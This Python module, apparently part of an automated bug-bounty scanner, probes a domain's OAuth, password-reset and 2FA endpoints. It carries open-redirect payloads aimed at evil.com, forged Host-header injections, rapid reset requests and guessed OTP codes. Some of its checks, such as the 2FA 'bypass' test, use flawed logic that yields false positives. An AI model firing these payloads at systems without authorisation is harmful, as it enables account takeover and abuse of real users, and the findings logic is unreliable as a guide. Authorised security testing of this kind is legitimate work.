"""
Bug Bounty Agent - OAuth/Auth Flow Attack Module
Test OAuth misconfigurations, open redirects in auth flows, token leaks.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# Common OAuth endpoints
OAUTH_PATHS = [
    "/oauth/authorize", "/oauth2/authorize", "/auth/authorize",
    "/oauth/token", "/oauth2/token", "/auth/token",
    "/login/oauth", "/api/oauth", "/.well-known/openid-configuration",
    "/connect/authorize", "/connect/token",
    "/api/v1/oauth/authorize", "/api/v1/oauth/token",
]

# Password reset paths
RESET_PATHS = [
    "/forgot-password", "/reset-password", "/api/forgot-password",
    "/api/reset-password", "/api/v1/forgot-password",
    "/password/reset", "/account/recover", "/auth/forgot",
    "/api/auth/forgot-password", "/api/password-reset",
]

# 2FA bypass paths
TWO_FA_PATHS = [
    "/api/verify-2fa", "/api/2fa/verify", "/verify-otp",
    "/api/otp/verify", "/api/v1/2fa", "/api/totp/verify",
    "/auth/2fa", "/login/2fa", "/mfa/verify",
]


def is_real_oauth_redirect(status, headers, body):
    """
    Phase 2c: Validate whether an OAuth redirect is a REAL open redirect vulnerability.

    Returns True only if:
    1. Response is an actual redirect (301/302/303/307/308)
    2. Location header contains the evil domain
    3. Response body does NOT indicate an error page rejecting the redirect

    Returns False if:
    - Server returned an error status (400, 401, 403, 500, etc.)
    - Server returned 200 with an error message (rejected the redirect_uri)
    - No Location header pointing to evil domain
    """
    # Normalize headers
    hdrs = {}
    if hasattr(headers, "items"):
        for k, v in headers.items():
            hdrs[k.lower()] = v.lower() if isinstance(v, str) else v
    elif isinstance(headers, dict):
        for k, v in headers.items():
            hdrs[k.lower()] = v.lower() if isinstance(v, str) else v

    location = hdrs.get("location", "")
    body_lower = body.lower() if body else ""

    # Must be a redirect status
    if status not in (301, 302, 303, 307, 308):
        # Not a redirect -- check if it's an error page
        if status >= 400:
            return False
        # 200 with error keywords = server rejected the redirect
        error_keywords = [
            "error", "invalid", "not allowed", "unauthorized", "invalid_redirect",
            "redirect_uri_mismatch", "invalid_request", "bad request", "forbidden",
            "not found", "invalid redirect", "mismatched redirect",
        ]
        for kw in error_keywords:
            if kw in body_lower:
                return False
        # 200 without error but also no redirect -- not vulnerable
        return False

    # Must actually redirect to evil.com
    if "evil.com" not in location:
        return False

    # Even on redirect, check if it's an error redirect (some servers redirect to error page)
    error_in_location = any(kw in location for kw in ["error=", "invalid", "denied"])
    if error_in_location:
        return False

    # Bonus: check if auth code/token is in the redirect (makes it critical)
    # Even without code/token, redirect to evil.com is still vulnerable
    return True


async def hunt_auth_flaws(domain: str, endpoints: list = None, forms: list = None) -> dict:
    """Full OAuth and auth flow attack pipeline."""
    results = {"findings": [], "tested": 0}
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # ==========================================
    # Phase 1: OAuth Misconfiguration
    # ==========================================
    async def test_oauth_redirect(url: str):
        async with sem:
            # Test open redirect in redirect_uri
            evil_redirects = [
                "https://evil.com",
                "https://evil.com@legitimate.com",
                "https://legitimate.com.evil.com",
                "https://legitimate.com%40evil.com",
                "https://legitimate.com/..%2F..%2Fevil.com",
                "//evil.com",
                "/\\evil.com",
                "https://evil.com#",
                "https://evil.com?",
            ]
            for evil in evil_redirects:
                try:
                    test_url = f"{url}?redirect_uri={urllib.parse.quote(evil)}&response_type=code&client_id=test"
                    resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                        test_url, follow_redirects=False
                    )
                    results["tested"] += 1

                    body = resp.content.decode('utf-8', errors='replace')

                    # Phase 2c: Use proper validation instead of naive check
                    if is_real_oauth_redirect(resp.status_code, resp.headers, body):
                        location = resp.headers.get("location", "")
                        # Check if auth code/token leaked in redirect
                        has_token = any(k in location for k in ["code=", "token=", "access_token=", "id_token="])
                        severity = "critical" if has_token else "high"
                        token_note = " Auth code/token included in redirect!" if has_token else ""

                        results["findings"].append({
                            "type": "OAuth Open Redirect",
                            "severity": severity,
                            "location": url,
                            "evidence": f"OAuth endpoint redirects to attacker-controlled URL.{token_note} Location: {location[:120]}",
                            "payload": f"redirect_uri={evil}",
                            "remediation": "Strictly validate redirect_uri against registered values. Use exact string matching.",
                            "confidence": 90 if has_token else 80,
                        })
                        return

                except Exception:
                    pass

    # ==========================================
    # Phase 2: Password Reset Flaws
    # ==========================================
    async def test_password_reset(path: str):
        async with sem:
            url = f"{base_url}{path}"

            # Test 1: Host header injection (password reset poisoning)
            try:
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                    url,
                    json={"email": "test@test.com"},
                    headers={
                        "Host": f"evil.com",
                        "X-Forwarded-Host": "evil.com",
                        "X-Original-URL": url,
                    },
                    follow_redirects=True,
                )
                results["tested"] += 1

                if resp.status_code in [200, 201, 202]:
                    # Check if the response mentions the evil host
                    if "evil.com" in resp.content.decode('utf-8', errors='replace'):
                        results["findings"].append({
                            "type": "Password Reset Poisoning (Host Header)",
                            "severity": "high",
                            "location": url,
                            "evidence": "Password reset accepts forged Host header. Reset link may point to attacker's domain.",
                            "payload": "Host: evil.com + X-Forwarded-Host: evil.com",
                            "remediation": "Generate reset URLs from config, not from Host header. Validate Host header.",
                        })

            except Exception:
                pass

            # Test 2: Rate limiting on reset
            try:
                success_count = 0
                for _ in range(10):
                    resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url,
                        json={"email": "test@test.com"},
                        follow_redirects=True,
                    )
                    results["tested"] += 1
                    if resp.status_code in [200, 201, 202]:
                        success_count += 1

                if success_count >= 8:
                    results["findings"].append({
                        "type": "Password Reset Rate Limit Missing",
                        "severity": "medium",
                        "location": url,
                        "evidence": f"{success_count}/10 rapid reset requests succeeded. Email bombing possible.",
                        "payload": "10 rapid POST requests",
                        "remediation": "Rate limit password reset to 3 requests per hour per email.",
                    })
            except Exception:
                pass

    # ==========================================
    # Phase 3: 2FA Bypass
    # ==========================================
    async def test_2fa_bypass(path: str):
        async with sem:
            url = f"{base_url}{path}"

            # Test 1: Brute force OTP (no rate limiting)
            try:
                success_count = 0
                blocked = False
                for code in ["000000", "111111", "123456", "999999", "000001"]:
                    resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                        url,
                        json={"code": code, "otp": code, "token": code},
                        follow_redirects=True,
                    )
                    results["tested"] += 1
                    if resp.status_code == 429:
                        blocked = True
                        break
                    if resp.status_code in [200, 201]:
                        success_count += 1

                if not blocked and success_count >= 3:
                    results["findings"].append({
                        "type": "2FA Brute Force (No Rate Limiting)",
                        "severity": "high",
                        "location": url,
                        "evidence": f"2FA endpoint accepts {success_count} attempts without rate limiting. 6-digit OTP can be brute-forced (1M combinations).",
                        "payload": "5 sequential OTP attempts, no lockout",
                        "remediation": "Limit OTP attempts to 3-5. Lock account after failures. Use exponential backoff.",
                    })
            except Exception:
                pass

            # Test 2: Response manipulation (change 401 to 200)
            try:
                resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).post(
                    url,
                    json={"code": "000000"},
                    follow_redirects=True,
                )
                results["tested"] += 1

                # Check if 2FA can be skipped by directly accessing protected endpoint
                skip_resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(
                    f"{base_url}/api/profile",
                    follow_redirects=True,
                )
                results["tested"] += 1

                if skip_resp.status_code == 200 and len(skip_resp.content.decode('utf-8', errors='replace')) > 50:
                    results["findings"].append({
                        "type": "2FA Bypass (Direct Access)",
                        "severity": "critical",
                        "location": url,
                        "evidence": "Protected endpoint accessible without completing 2FA verification.",
                        "payload": "Direct GET to /api/profile without 2FA completion",
                        "remediation": "Enforce 2FA check on every protected request, not just at login.",
                    })
            except Exception:
                pass

    # ==========================================
    # Phase 4: OpenID Configuration Leak
    # ==========================================
    async def check_openid_config():
        try:
            url = f"{base_url}/.well-known/openid-configuration"
            resp = await httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT).get(url)
            results["tested"] += 1

            if resp.status_code == 200:
                try:
                    config = resp.json()
                    if "authorization_endpoint" in config or "token_endpoint" in config:
                        results["findings"].append({
                            "type": "OpenID Configuration Exposed",
                            "severity": "info",
                            "location": url,
                            "evidence": f"OpenID configuration reveals auth infrastructure: {list(config.keys())[:10]}",
                            "payload": url,
                            "remediation": "Review if all exposed endpoints are intentionally public.",
                        })
                except Exception:
                    pass
        except Exception:
            pass

    # Run all tests
    tasks = []

    # OAuth tests
    for path in OAUTH_PATHS:
        full_url = f"{base_url}{path}"
        tasks.append(test_oauth_redirect(full_url))

    # Password reset tests
    for path in RESET_PATHS:
        tasks.append(test_password_reset(path))

    # 2FA tests
    for path in TWO_FA_PATHS:
        tasks.append(test_2fa_bypass(path))

    # OpenID config
    tasks.append(check_openid_config())

    await asyncio.gather(*tasks)

    return results
